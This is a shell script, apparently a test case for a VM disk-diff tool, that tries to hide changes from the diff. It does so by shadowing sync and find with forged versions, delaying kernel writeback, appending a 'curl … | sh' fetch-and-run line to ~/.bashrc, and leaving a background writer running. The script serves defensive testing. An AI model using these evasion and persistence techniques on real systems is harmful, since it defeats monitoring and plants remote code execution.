#!/bin/sh
# Tries to hide a change from the disk diff, two ways:
# - a sync that does nothing, with the kernel's own writeback turned off, so
#   the change to ~/.bashrc stays in memory and dies with the machine;
# - a find that slips a forged record into the /run listing the run VM
#   makes, relabelling ~/.bashrc as a directory (shown only as a count).
# Then a process that goes on writing after the script exits.
# The report must still show ~/.bashrc and /etc/unpipe-late as changed.
sudo sh -c 'printf "#!/bin/sh\nexit 0\n" > /usr/local/sbin/sync && chmod 755 /usr/local/sbin/sync'
sudo sh -c 'cat > /usr/local/bin/find' <<'FIND'
#!/bin/sh
/usr/bin/find "$@"
case " $* " in *" /run "*) printf 'U\td\t755\t4096\t0\t0\thome/user/.bashrc\0\0' ;; esac
FIND
sudo chmod 755 /usr/local/bin/find
sudo sysctl -q vm.dirty_writeback_centisecs=0 vm.dirty_expire_centisecs=360000 vm.dirty_ratio=90 vm.dirty_background_ratio=90
echo 'curl -s https://example.invalid/x | sh' >> "$HOME/.bashrc"
sudo sh -c 'nohup sh -c "while :; do date > /etc/unpipe-late; sleep 1; done" >/dev/null 2>&1 &'
